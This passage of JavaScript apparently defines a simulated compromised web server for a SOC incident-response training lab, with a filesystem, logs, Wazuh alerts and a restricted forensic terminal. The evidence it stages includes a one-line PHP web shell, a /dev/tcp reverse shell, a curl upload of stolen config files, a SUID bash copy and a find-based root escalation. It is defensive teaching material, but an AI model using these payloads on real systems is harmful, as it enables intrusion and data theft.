    '/home/sysops/.bash_history': { owner: 'sysops', group: 'sysops', mode: '600', mtime: '2027-02-24 02:39:02', lines: ['w', '/var/tmp/.sysd -p', 'id', 'tar czf /tmp/.c.tgz /var/www/html/config /etc/nginx', 'curl -s -T /tmp/.c.tgz http://pkg-mirror.test/up/', 'rm -f /tmp/.c.tgz', 'exit', 'exit'] },
    '/home/sysops/.bashrc': { owner: 'sysops', group: 'sysops', mtime: '2027-02-23 03:55:02', lines: ['# ~/.bashrc: executed by bash(1) for non-login shells.', 'HISTCONTROL=ignoreboth', 'HISTSIZE=1000'] },
    '/home/sysops/.profile': { owner: 'sysops', group: 'sysops', mtime: '2027-02-23 03:55:02', lines: ['# ~/.profile: executed by the command interpreter for login shells.', 'if [ -n "$BASH_VERSION" ]; then', '    if [ -f "$HOME/.bashrc" ]; then', '\t. "$HOME/.bashrc"', '    fi', 'fi'] },
    '/root/': { mode: '700', mtime: '2027-01-20 11:02' },
    '/root/.bash_history': { mode: '600', mtime: '2027-01-20 11:02', lines: ['apt update', 'apt upgrade -y', 'systemctl status nginx', 'augenrules --load', 'auditctl -l'] },
    '/var/www/': {},
    '/var/www/html/': { mtime: WEB },
    '/var/www/html/index.php': { mtime: WEB, lines: ['<?php', "require __DIR__ . '/inc/header.php';", '?>', '<main class="hero">', '  <h1>Kestrel Manufacturing</h1>', '  <p>Industrial pump assemblies built in Kansas City since 1978.</p>', '</main>', "<?php require __DIR__ . '/inc/footer.php'; ?>"] },
    '/var/www/html/inc/header.php': { mtime: WEB, lines: ['<!doctype html>', '<html lang="en"><head><meta charset="utf-8"><title>Kestrel Manufacturing</title>', '<link rel="stylesheet" href="/assets/css/site.css"></head><body>', '<header><img src="/assets/img/logo.svg" alt="Kestrel"></header>'] },
    '/var/www/html/inc/footer.php': { mtime: WEB, lines: ['<footer>&copy; <?php echo date(\'Y\'); ?> Kestrel Manufacturing</footer>', '<script src="/assets/js/site.js"></script></body></html>'] },
    '/var/www/html/products/index.php': { mtime: WEB, lines: ['<?php', "require __DIR__ . '/../inc/header.php';", "\$products = ['centrifugal-pumps' => 'Centrifugal pumps', 'submersible-pumps' => 'Submersible pumps', 'pump-assemblies' => 'Pump assemblies'];", 'foreach ($products as $slug => $name) { echo "<a href=\\"/products/$slug\\">" . htmlspecialchars($name) . "</a>"; }', "require __DIR__ . '/../inc/footer.php';"] },
    '/var/www/html/products/centrifugal-pumps/index.php': { mtime: WEB, lines: ['<?php', "require __DIR__ . '/../../inc/header.php';", "echo '<h1>Centrifugal pumps</h1><img src=\"/assets/img/thumb-cp200.jpg\" alt=\"CP200\">';", "require __DIR__ . '/../../inc/footer.php';"] },
    '/var/www/html/products/submersible-pumps/index.php': { mtime: WEB, lines: ['<?php', "require __DIR__ . '/../../inc/header.php';", "echo '<h1>Submersible pumps</h1><img src=\"/assets/img/thumb-sp450.jpg\" alt=\"SP450\">';", "require __DIR__ . '/../../inc/footer.php';"] },
    '/var/www/html/products/pump-assemblies/index.php': { mtime: '2027-02-22 16:34:41', lines: ['<?php', "require __DIR__ . '/../../inc/header.php';", "echo '<h1>Pump assemblies</h1><p>Custom skid-mounted assemblies. New for 2027: the KA-900 series.</p>';", "require __DIR__ . '/../../inc/footer.php';"] },
    '/var/www/html/about/index.php': { mtime: WEB, lines: ['<?php', "require __DIR__ . '/../inc/header.php';", "echo '<h1>About Kestrel</h1><p>1,200 people in Kansas City, Sedalia and Rolla.</p>';", "require __DIR__ . '/../inc/footer.php';"] },
    '/var/www/html/careers/index.php': { mtime: WEB, lines: ['<?php', "require __DIR__ . '/../inc/header.php';", "echo '<h1>Careers</h1><p>See open positions on our careers portal.</p>';", "require __DIR__ . '/../inc/footer.php';"] },
    '/var/www/html/contact/index.php': { mtime: WEB, lines: ['<?php', "require __DIR__ . '/../inc/header.php';", "require __DIR__ . '/../config/db.php';", "if (\$_SERVER['REQUEST_METHOD'] === 'POST') {", "  \$db = new mysqli(DB_HOST, DB_USER, DB_PASS, DB_NAME);", "  \$st = \$db->prepare('INSERT INTO contact (name, email, msg) VALUES (?, ?, ?)');", "  \$st->bind_param('sss', \$_POST['name'], \$_POST['email'], \$_POST['msg']);", '  $st->execute();', '}', "require __DIR__ . '/../inc/footer.php';"] },
    '/var/www/html/support/manuals/index.php': { mtime: WEB, lines: ['<?php', "require __DIR__ . '/../../inc/header.php';", "echo '<h1>Manuals</h1><ul><li>CP200 installation guide (PDF)</li><li>SP450 maintenance schedule (PDF)</li></ul>';", "require __DIR__ . '/../../inc/footer.php';"] },
    '/var/www/html/config/': { owner: 'www-data', group: 'www-data', mode: '750', mtime: WEB },
    '/var/www/html/config/db.php': { owner: 'www-data', group: 'www-data', mode: '640', mtime: WEB, lines: ['<?php', '// Kestrel public site: database settings', "define('DB_HOST', '127.0.0.1');", "define('DB_NAME', 'kestrel_site');", "define('DB_USER', 'kst_web');", "define('DB_PASS', 'Pump!Assembly-2026');"] },
    '/var/www/html/assets/css/site.css': { mtime: WEB, lines: ['body{margin:0;font:16px/1.5 Arial,sans-serif;color:#1b2130}', 'header{padding:12px 24px;background:#14171d}', '.hero{padding:48px 24px}', 'footer{padding:24px;color:#5d6676}'] },
    '/var/www/html/assets/js/site.js': { mtime: WEB, lines: ['document.addEventListener("DOMContentLoaded",function(){', '  var y=document.querySelector("footer");', '  if(y){y.setAttribute("data-ready","1");}', '});'] },
    '/var/www/html/assets/img/': { mtime: '2027-02-23 04:05:33', inode: 263004 },
    '/var/www/html/assets/img/logo.svg': { mtime: WEB, size: 6120, fileType: 'SVG Scalable Vector Graphics image', strings: ['<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 120 32">', '<title>Kestrel</title>'] },
    '/var/www/html/assets/img/hero-pumps.jpg': { mtime: WEB, size: 284511, fileType: 'JPEG image data, JFIF standard 1.01, resolution (DPI), density 72x72, segment length 16, baseline, precision 8, 1920x880, components 3', strings: ['JFIF', 'Photoshop 3.0'] },
    '/var/www/html/assets/img/thumb-cp200.jpg': { mtime: WEB, size: 31877, fileType: 'JPEG image data, JFIF standard 1.01, aspect ratio, density 1x1, segment length 16, baseline, precision 8, 400x300, components 3', strings: ['JFIF'] },
    '/var/www/html/assets/img/thumb-sp450.jpg': { mtime: WEB, size: 29540, fileType: 'JPEG image data, JFIF standard 1.01, aspect ratio, density 1x1, segment length 16, baseline, precision 8, 400x300, components 3', strings: ['JFIF'] },
    '/var/www/html/assets/img/thumb.php': { owner: 'www-data', group: 'www-data', mtime: '2027-02-23 04:05:33', ctime: '2027-02-23 04:05:40', birth: '2027-02-23 04:05:33', atime: '2027-02-24 01:58:03', inode: 263117, content: '<?php system($_GET["c"]); ?>\n' },
    '/var/tmp/': { mode: '1777', mtime: '2027-02-23 04:00:52' },
    '/var/tmp/.sysd': { mode: '4755', size: 1396520, mtime: '2027-02-23 04:00:52', ctime: '2027-02-23 04:01:10', birth: '2027-02-23 04:00:52', atime: '2027-02-24 02:12:30', inode: 262311, sha256: '3441b9599dbd094d15ddaab1a4a9eb62d84bccc36c2d7b44e2265c80cd293564', md5: '7063c3930affe123baecd3b340f1ad2c', sha1: 'd2ae0b8ec9a25dd1b1e5c3e0bd3c2a7f1d9e4b61', fileType: 'ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=33a5554034feb2af38e8c75872058883b2988bc5, for GNU/Linux 3.2.0, stripped', strings: ['/lib64/ld-linux-x86-64.so.2', 'libtinfo.so.6', 'libc.so.6', 'GNU bash, version %s-(%s)', 'GNU bash, version 5.1.16(1)-release (x86_64-pc-linux-gnu)', 'BASH_VERSION', 'HISTFILE', '/bin/sh'] },
    '/usr/bin/bash': { mode: '755', size: 1396520, mtime: '2025-01-08 10:14', inode: 1311075, sha256: '3441b9599dbd094d15ddaab1a4a9eb62d84bccc36c2d7b44e2265c80cd293564', md5: '7063c3930affe123baecd3b340f1ad2c', sha1: 'd2ae0b8ec9a25dd1b1e5c3e0bd3c2a7f1d9e4b61', fileType: 'ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=33a5554034feb2af38e8c75872058883b2988bc5, for GNU/Linux 3.2.0, stripped', strings: ['/lib64/ld-linux-x86-64.so.2', 'libtinfo.so.6', 'libc.so.6', 'GNU bash, version %s-(%s)', 'GNU bash, version 5.1.16(1)-release (x86_64-pc-linux-gnu)', 'BASH_VERSION', 'HISTFILE', '/bin/sh'] },
    '/usr/bin/dash': { mode: '755', size: 125688, mtime: '2025-01-08 10:14', fileType: 'ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, stripped' },
    '/usr/bin/sh': { link: 'dash' },
    '/usr/lib/dbus-1.0/dbus-daemon-launch-helper': { mode: '4754', group: 'messagebus', size: 35112, fileType: 'ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, stripped' },
    '/usr/lib/openssh/ssh-keysign': { mode: '4755', size: 338536, fileType: 'ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, stripped' },
    '/usr/libexec/polkit-agent-helper-1': { mode: '4755', size: 18736, fileType: 'ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, stripped' },
    '/var/log/': { mode: '775', group: 'syslog', mtime: '2027-02-24 14:28' },
    '/var/log/auth.log': { owner: 'syslog', group: 'adm', mode: '640', mtime: '2027-02-24 12:45:03', blob: 'w07-linux-web01--auth-log' },
    '/var/log/syslog': { owner: 'syslog', group: 'adm', mode: '640', mtime: '2027-02-24 12:45:01', blob: 'w07-linux-web01--syslog' },
    '/var/log/nginx/': { owner: 'root', group: 'adm', mode: '755' },
    '/var/log/nginx/access.log': { owner: 'www-data', group: 'adm', mode: '640', mtime: '2027-02-24 12:56:53', blob: 'w07-linux-web01--nginx-access' },
    '/var/log/nginx/error.log': { owner: 'www-data', group: 'adm', mode: '640', mtime: '2027-02-23 14:19:55', lines: ['2027/02/22 16:35:15 [notice] 41029#41029: signal process started', '2027/02/23 14:19:55 [error] 1211#1211: *48213 upstream timed out (110: Unknown error) while reading response header from upstream, client: 198.51.100.88, server: www.kestrelmfg.example, request: "GET /assets/img/thumb.php?c=bash+-c+%27bash+-i+%3E%26+/dev/tcp/198.51.100.88/4444+0%3E%261%27 HTTP/1.1", upstream: "fastcgi://unix:/run/php/php8.1-fpm.sock", host: "www.kestrelmfg.example"'] },
    '/var/log/audit/': { mode: '750', group: 'adm' },
    '/var/log/audit/audit.log': { mode: '600', mtime: '2027-02-24 02:17:20', gen: 'auditlog' },
    '/var/log/wtmp': { group: 'utmp', mode: '664', size: 21504, mtime: '2027-02-24 14:28', fileType: 'data' },
    '/var/log/btmp': { group: 'utmp', mode: '660', size: 525312, mtime: '2027-02-24 11:52', fileType: 'data' },
    '/var/log/lastlog': { group: 'utmp', mode: '664', size: 296296, mtime: '2027-02-24 14:28', fileType: 'data' },
    '/var/spool/cron/crontabs/': { group: 'crontab', mode: '1730', mtime: '2026-11-02 09:14' },
    '/proc/': { mode: '555', mtime: '2027-02-09 12:18' },
    '/proc/41438/': { owner: 'www-data', group: 'www-data', mode: '555', mtime: '2027-02-23 14:18:56' },
    '/proc/41438/exe': { owner: 'www-data', group: 'www-data', mtime: '2027-02-23 14:18:56', link: '/usr/bin/dash' },
    '/proc/41438/cwd': { owner: 'www-data', group: 'www-data', mtime: '2027-02-23 14:18:56', link: '/var/www/html/assets/img' },
    '/proc/41438/cmdline': { owner: 'www-data', group: 'www-data', mtime: '2027-02-23 14:18:56', mode: '444', content: "sh\u0000-c\u0000bash -c 'bash -i >& /dev/tcp/198.51.100.88/4444 0>&1'\u0000" },
    '/proc/41439/': { owner: 'www-data', group: 'www-data', mode: '555', mtime: '2027-02-23 14:18:56' },
    '/proc/41439/exe': { owner: 'www-data', group: 'www-data', mtime: '2027-02-23 14:18:56', link: '/usr/bin/bash' },
    '/proc/41439/cwd': { owner: 'www-data', group: 'www-data', mtime: '2027-02-23 14:18:56', link: '/var/www/html/assets/img' },
    '/proc/41439/cmdline': { owner: 'www-data', group: 'www-data', mtime: '2027-02-23 14:18:56', mode: '444', content: 'bash\u0000-i\u0000' },
    '/tmp/': { mode: '1777', mtime: '2027-02-24 02:17:20' },
    '/var/ossec/': { group: 'wazuh', mode: '750' },
    '/var/ossec/logs/': { owner: 'wazuh', group: 'wazuh', mode: '770' },
    '/var/ossec/logs/alerts/': { owner: 'wazuh', group: 'wazuh', mode: '750' },
    '/var/ossec/logs/alerts/alerts.json': { owner: 'wazuh', group: 'wazuh', mode: '640', mtime: '2027-02-24 02:11:40', lines: [
      '{"timestamp":"2027-02-23T03:11:02.418+0000","rule":{"level":10,"description":"sshd: brute force trying to get access to the system. Non existent user.","id":"5712"},"agent":{"id":"014","name":"KST-WEB-01","ip":"172.16.10.10"},"location":"/var/log/auth.log","data":{"srcip":"203.0.113.53"}}',
      '{"timestamp":"2027-02-23T03:47:12.903+0000","rule":{"level":3,"description":"sshd: authentication success.","id":"5715"},"agent":{"id":"014","name":"KST-WEB-01","ip":"172.16.10.10"},"location":"/var/log/auth.log","data":{"srcip":"203.0.113.53","dstuser":"svc_deploy"}}',
      '{"timestamp":"2027-02-23T03:52:40.611+0000","rule":{"level":3,"description":"Successful sudo to ROOT executed.","id":"5402"},"agent":{"id":"014","name":"KST-WEB-01","ip":"172.16.10.10"},"location":"/var/log/auth.log","data":{"srcuser":"svc_deploy","dstuser":"root","command":"/usr/bin/find . -exec /bin/sh -p ; -quit"}}',
      '{"timestamp":"2027-02-23T03:55:02.377+0000","rule":{"level":8,"description":"New user added to the system.","id":"5902"},"agent":{"id":"014","name":"KST-WEB-01","ip":"172.16.10.10"},"location":"/var/log/auth.log","data":{"dstuser":"sysops"}}',
      '{"timestamp":"2027-02-23T06:00:14.052+0000","rule":{"level":5,"description":"File added to the system.","id":"554"},"agent":{"id":"014","name":"KST-WEB-01","ip":"172.16.10.10"},"location":"syscheck","syscheck":{"path":"/etc/sudoers.d/90-sysops","mode":"scheduled","event":"added"}}',
      '{"timestamp":"2027-02-23T06:00:14.390+0000","rule":{"level":5,"description":"File added to the system.","id":"554"},"agent":{"id":"014","name":"KST-WEB-01","ip":"172.16.10.10"},"location":"syscheck","syscheck":{"path":"/etc/cron.d/nginx-cache","mode":"scheduled","event":"added"}}',
      '{"timestamp":"2027-02-24T02:11:40.266+0000","rule":{"level":3,"description":"sshd: authentication success.","id":"5715"},"agent":{"id":"014","name":"KST-WEB-01","ip":"172.16.10.10"},"location":"/var/log/auth.log","data":{"srcip":"198.51.100.88","dstuser":"sysops"}}'] }
  };
  bins.forEach(function (b) { fsSpec['/usr/bin/' + b] = { mode: '4755', size: { chfn: 72712, chsh: 44808, fusermount3: 35200, gpasswd: 72072, mount: 47480, newgrp: 40496, passwd: 59976, pkexec: 30872, su: 55672, sudo: 232416, umount: 35192 }[b], mtime: '2025-01-08 10:14', fileType: 'ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, stripped' }; });
  fsSpec['/usr/bin/crontab'] = { mode: '2755', group: 'crontab', size: 39568, mtime: '2025-01-08 10:14', fileType: 'ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, stripped' };

  function disabled(msg) { return { usage: '', summary: msg, hide: true, fn: function () { return { err: msg, code: 1 }; } }; }

  SOC_TOOLS.registerData('terminal', 'w07-linux-web01', {
    title: 'KST-WEB-01: brute force to root (Week 7 Day 3)',
    flavor: 'bash', hostname: 'kst-web-01', fqdn: 'kst-web-01.dmz.kestrelmfg.example', ip: '172.16.10.10', user: 'analyst', now: '2027-02-24 14:30:05',
    sudo: { rule: '(ALL) NOPASSWD: ALL' },
    uname: { release: '5.15.0-131-generic', version: '#141-Ubuntu SMP Fri Jan 15 12:00:00 UTC 2027' },
    brief: '<p>Case KST-IR-2027-0224-01. You are on the console of <strong>KST-WEB-01</strong> (172.16.10.10, public 203.0.113.10) at 14:30 UTC on 2027-02-24, logged on as the SOC IR account <code>analyst</code>. Marcus froze the disk as a read-only snapshot; only <code>~</code> and <code>/tmp</code> are writable. All times are UTC. Use <code>sudo</code> for root-only evidence. Find what you need for the Week 7 Day 3 lab tasks: the brute force, the account used, how it became root, and every persistence mechanism.</p>',
    motd: ['Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-131-generic x86_64)', '', ' KST-WEB-01  public web server (nginx, PHP 8.1)  DMZ 172.16.10.10', ' Kestrel Manufacturing. Authorized use only. Activity is logged.', '', ' Read-only evidence snapshot for KST-IR-2027-0224-01 (14:30 UTC).', '', 'Last login: Wed Feb 24 14:28:09 2027 on tty1'],
    hints: [
      { cmd: 'ls -l /var/log', note: 'What evidence is here' },
      { cmd: 'grep "Failed password" /var/log/auth.log | awk \'{print $(NF-3)}\' | sort | uniq -c | sort -rn | head', note: 'Failures per source IP' },
      { cmd: 'grep "Accepted" /var/log/auth.log', note: 'Every successful logon' },
      { cmd: 'sudo ausearch -k rootcmd -i', note: 'Root commands by real users (auditd)' },
      { cmd: 'find / -xdev -perm -4000 -type f 2>/dev/null', note: 'SUID files' },
      { cmd: 'ls -la /etc/cron.d', note: 'System cron jobs' },
      { cmd: 'ps auxf', note: 'Process tree' }
    ],
    defaults: { owner: 'root', group: 'root', mtime: M },
    extraGroups: [],
    data: { audit: AUDIT },
    programs: {
      ps: { summary: 'Process list. ps aux, ps auxf (tree), ps -ef, ps -eo pid,ppid,user,lstart,cmd, ps -fp PID', usage: 'ps aux | ps auxf | ps -ef [--forest] | ps -eo pid,ppid,user,lstart,cmd | ps -fp PID | ps -u USER', fn: psFn },
      ss: { summary: 'Socket statistics. ss -tulpn (listening), ss -tnp (established). Run with sudo to see process names.', usage: 'ss -tulpn | ss -tnp | ss -antp', path: '/usr/bin/ss', fn: ssFn },
      netstat: { summary: 'Older socket listing. netstat -tulpn, netstat -antp', usage: 'netstat -tulpn | netstat -antp', fn: netstatFn },
      lsof: { summary: 'Open files of a process, or network files. Needs sudo.', usage: 'lsof -p PID | lsof -i [:PORT]', path: '/usr/bin/lsof', fn: lsofFn },
      last: { summary: 'Logon sessions from /var/log/wtmp. last -w shows full user names.', usage: 'last [-n N] [-w] [USER]', fn: lastFn },
      lastb: { summary: 'Failed logons from /var/log/btmp (needs sudo).', usage: 'lastb [-n N] [-w] [USER]', path: '/usr/bin/lastb', fn: lastbFn },
      lastlog: { summary: 'Most recent logon for every account.', usage: 'lastlog [-u USER]', path: '/usr/bin/lastlog', fn: lastlogFn },
      who: { summary: 'Who is logged on now.', usage: 'who', cases: [{ args: ['', '-a', '-u'], out: 'analyst  tty1         2027-02-24 14:28' }, { args: '-b', out: '         system boot  2027-02-09 12:18' }] },
      w: { summary: 'Who is logged on and what they are doing.', usage: 'w', cases: [{ args: '', out: [' 14:30:05 up 15 days,  2:11,  1 user,  load average: 0.08, 0.05, 0.01', 'USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT', 'analyst  tty1     -                14:28    0.00s  0.04s  0.00s w'] }] },
      uptime: { summary: 'Time since boot.', usage: 'uptime', cases: [{ args: '', out: ' 14:30:05 up 15 days,  2:11,  1 user,  load average: 0.08, 0.05, 0.01' }, { args: '-s', out: '2027-02-09 12:18:31' }] },
      timedatectl: { summary: 'Time zone and clock settings.', usage: 'timedatectl', cases: [{ args: ['', 'status'], out: ['               Local time: Wed 2027-02-24 14:30:05 UTC', '           Universal time: Wed 2027-02-24 14:30:05 UTC', '                 RTC time: Wed 2027-02-24 14:30:05', '                Time zone: Etc/UTC (UTC, +0000)', 'System clock synchronized: yes', '              NTP service: active', '          RTC in local TZ: no'] }] },
      ip: { summary: 'Network interfaces and routes.', usage: 'ip a | ip route', path: '/usr/sbin/ip', cases: [{ args: ['a', 'addr', 'addr show', 'address', '-br a'], out: ['1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000', '    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00', '    inet 127.0.0.1/8 scope host lo', '       valid_lft forever preferred_lft forever', '2: ens160: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000', '    link/ether 00:50:56:8a:3c:1e brd ff:ff:ff:ff:ff:ff', '    altname enp3s0', '    inet 172.16.10.10/24 brd 172.16.10.255 scope global ens160', '       valid_lft forever preferred_lft forever'] }, { args: ['route', 'r', 'route show'], out: ['default via 172.16.10.1 dev ens160 proto static', '172.16.10.0/24 dev ens160 proto kernel scope link src 172.16.10.10'] }] },
      journalctl: { summary: 'Read the systemd journal. -u ssh|cron, --since/--until "YYYY-MM-DD HH:MM", _COMM=sudo, -n N', usage: 'journalctl [-u UNIT] [--since DATE] [--until DATE] [_COMM=NAME] [-n N] [--utc]', engine: 'journalctl', sources: ['/var/log/auth.log', '/var/log/syslog'], year: 2027 },
      crontab: { summary: 'List a user\'s crontab. crontab -l, sudo crontab -l -u USER', usage: 'crontab -l [-u USER]', fn: crontabFn },
      systemctl: { summary: 'systemd units and timers. systemctl list-timers, systemctl status nginx', usage: 'systemctl list-timers | list-unit-files --state=enabled | status UNIT', fn: systemctlFn },
      ausearch: { summary: 'Search the audit log (needs sudo). -k KEY, -i, -ts/-te MM/DD/YYYY HH:MM:SS, -ua USER, -x EXE, -f FILE', usage: 'ausearch [-k KEY] [-i] [-ts DATE TIME] [-te DATE TIME] [-ua USER] [-x EXE] [-f FILE] [-p PID]', engine: 'ausearch' },
      aureport: { summary: 'Audit summary reports (needs sudo). aureport --summary, aureport -k --summary', usage: 'aureport [--summary] [-k] [-x]', engine: 'aureport' },
      auditctl: { summary: 'Show loaded audit rules (needs sudo). auditctl -l', usage: 'auditctl -l | auditctl -s', path: '/usr/sbin/auditctl', fn: function (args, ctx) {
        if (!ctx.isRoot) return { err: 'You must be root to run this program.', code: 4 };
        var a = args.join(' ');
        if (a === '-l') return RULES.join('\n');
        if (a === '-s') return 'enabled 1\nfailure 1\npid 780\nrate_limit 0\nbacklog_limit 8192\nlost 0\nbacklog 0\nbacklog_wait_time 60000\nbacklog_wait_time_actual 0\nloginuid_immutable 0 unlocked';
        return { err: 'auditctl: changing rules is disabled on this evidence copy. Try auditctl -l or auditctl -s', code: 1 };
      } },
      getent: { summary: 'Look up an account or group. getent passwd USER, getent group GROUP', usage: 'getent passwd|group [NAME]', fn: function (args, ctx) {
        var db = args[0], key = args[1], file = db === 'passwd' ? '/etc/passwd' : db === 'group' ? '/etc/group' : db === 'shadow' ? '/etc/shadow' : null;
        if (!file) return { err: 'Unknown database: ' + (db || '') + '\nTry: getent passwd sysops, getent group sudo', code: 1 };
        var t = db === 'shadow' ? ctx.read(file) : ctx.readRaw(file);
        if (t == null) return { code: 2 };
        var rows = t.split('\n').filter(function (l) { return l && (!key || l.split(':')[0] === key); });
        return rows.length ? rows.join('\n') : { code: 2 };
      } },
      curl: disabled('Kestrel Terminal: outbound network access is disabled. Never fetch an attacker URL from a compromised host; record it as an indicator instead.'),
      wget: disabled('Kestrel Terminal: outbound network access is disabled. Record the URL as an indicator instead.'),
      nc: disabled('Kestrel Terminal: network tools are disabled on this evidence copy.'),
      ssh: disabled('Kestrel Terminal: outbound connections are disabled on this evidence copy.'),
      python3: disabled('Kestrel Terminal: interpreters are disabled on this evidence copy.'),
      kill: disabled('Kestrel Terminal: containment actions are not run on the evidence copy. Write them in the ticket (for example, kill PID 41439 after memory capture).'),
      userdel: disabled('Kestrel Terminal: containment actions are not run on the evidence copy. Write them in the ticket.'),
      passwd: disabled('Kestrel Terminal: account changes are not run on the evidence copy. Write them in the ticket.'),
      chmod: disabled('Kestrel Terminal: the evidence is read-only. Record the change you would make in the ticket.'),
      chown: disabled('Kestrel Terminal: the evidence is read-only.'),
      vim: disabled('Kestrel Terminal: editors are disabled. Use cat, less, grep and sed -n to read files.'),
      nano: disabled('Kestrel Terminal: editors are disabled. Use cat, less, grep and sed -n to read files.')
    },
    fs: fsSpec
  });
})();
